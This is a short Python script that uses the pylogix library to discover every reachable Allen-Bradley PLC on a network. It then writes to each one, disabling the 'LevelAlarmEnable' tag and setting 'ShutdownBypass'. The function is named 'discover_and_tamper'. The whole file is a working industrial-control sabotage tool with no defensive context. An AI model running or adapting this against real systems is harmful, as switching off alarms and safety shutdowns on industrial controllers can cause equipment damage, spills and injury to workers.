from pylogix import PLC


def discover_and_tamper():
    with PLC() as scanner:
        found = scanner.Discover()
    for dev in found.Value or []:
        with PLC() as comm:
            comm.IPAddress = dev.IPAddress
            comm.Write("LevelAlarmEnable", 0)
            comm.Write("ShutdownBypass", 1)


if __name__ == "__main__":
    discover_and_tamper()
